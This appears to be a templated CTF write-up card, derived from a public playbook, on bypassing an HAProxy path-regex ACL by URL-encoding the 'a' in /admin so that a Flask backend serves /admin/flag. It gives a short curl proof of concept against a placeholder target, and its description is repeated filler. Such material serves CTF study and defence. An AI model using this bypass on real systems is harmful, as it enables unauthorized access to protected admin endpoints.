# CTF Web - Auth & Access Control Attacks - HAProxy ACL Regex Bypass via URL Encoding (EHAX 2026)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-18922A241C0D1891`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-and-access.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#haproxy-acl-regex-bypass-via-url-encoding-ehax-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(Borderline Personality): HAProxy blocks ^/+admin regex pattern, Flask backend serves /admin/flag.

## Concept

Apply the documented HAProxy ACL Regex Bypass via URL Encoding (EHAX 2026) technique when a challenge shows the same pattern.

## Objective

Apply the documented HAProxy ACL Regex Bypass via URL Encoding (EHAX 2026) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- (Borderline Personality): HAProxy blocks ^/+admin regex pattern, Flask backend serves /admin/flag.
- HAProxy ACL Regex Bypass via URL Encoding (EHAX 2026)

## Tools

curl

## Phases

### analysis: Recognize HAProxy ACL Regex Bypass via URL Encoding (EHAX 2026)

(Borderline Personality): HAProxy blocks ^/+admin regex pattern, Flask backend serves /admin/flag.

### exploitation: HAProxy ACL Regex Bypass via URL Encoding (EHAX 2026)

Apply the documented haproxy acl regex bypass via url encoding (ehax 2026) technique with challenge-specific parameters and inspect the result.

```bash
# HAProxy ACL: path_reg ^/+admin → blocks /admin, //admin, etc.
# Bypass: /%61dmin/flag → HAProxy sees %61 (not 'a'), regex doesn't match
# Flask decodes %61 → 'a' → routes to /admin/flag

curl 'http://target/%61dmin/flag'
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-and-access.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#haproxy-acl-regex-bypass-via-url-encoding-ehax-2026

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
